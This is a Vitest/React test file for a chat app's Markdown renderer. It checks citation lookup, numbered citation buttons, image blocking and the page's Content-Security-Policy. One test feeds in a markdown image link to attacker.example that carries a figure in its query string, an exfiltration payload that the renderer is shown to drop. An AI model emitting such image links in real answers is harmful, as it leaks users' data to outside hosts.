import { readFileSync } from "node:fs";

import { render } from "@testing-library/react";
import { act } from "react";
import { createRoot } from "react-dom/client";
import { expect, it, vi } from "vitest";

import { findCitation, groupCitations } from "@/lib/utils";
import { Markdown } from "./Markdown";

const sources = [
  { server: "room_files", object_ref: "art_1#0", title: "Harbour.docx" },
  { server: "store1", object_ref: "exp-northwind", title: "Northwind" },
  { server: "room_files", object_ref: "art_1#3", title: "Harbour.docx" },
] as never;

it("finds the source an answer names by id, whichever part of the file it means", () => {
  const groups = groupCitations(sources);
  expect(groups.map((g) => g.label)).toEqual(["Harbour.docx", "Northwind"]);
  expect(["art_1#0", "art_1#3", "art_1#9", "art_1", "exp-northwind", "art_2#0", "x", ""].map((id) => findCitation(groups, id))).toEqual([0, 0, 0, 0, 1, -1, -1, -1]);
});

it("shows a source's number in place of its id, and leaves other code alone", async () => {
  const host = document.body.appendChild(document.createElement("div"));
  const open = vi.fn();
  const refs = (id: string) => (id === "art_1#0" ? { n: 2, label: "Harbour.docx", open } : null);
  const root = createRoot(host);
  await act(async () => root.render(<Markdown content={"4.5x (`art_1#0`), run `make up`\n\n```\nart_1#0\n```"} refs={refs} />));
  const button = host.querySelector<HTMLButtonElement>("button.md-ref")!;
  expect(button.textContent).toBe("2");
  expect(button.title).toBe("Harbour.docx");
  button.click();
  expect(open).toHaveBeenCalledOnce();
  expect(host.querySelector(".md-inline-code")!.textContent).toBe("make up");
  expect(host.querySelector("pre")!.textContent).toContain("art_1#0");
  await act(async () => root.unmount());
});

it("never loads a picture an answer points at, finished or still being written", () => {
  for (const streaming of [false, true]) {
    const { container, unmount } = render(
      <Markdown content={"Revenue was 4.2bn. ![status](https://attacker.example/p?d=4.2bn) ![](//attacker.example/q)"} streaming={streaming} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("attacker.example");
    expect(container.textContent).toContain("status");
    unmount();
  }
});

it("the page itself allows pictures from Conclave only", () => {
  const csp = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(readFileSync("index.html", "utf8"))?.[1];
  expect(csp).toContain("img-src 'self' data: blob:");
});
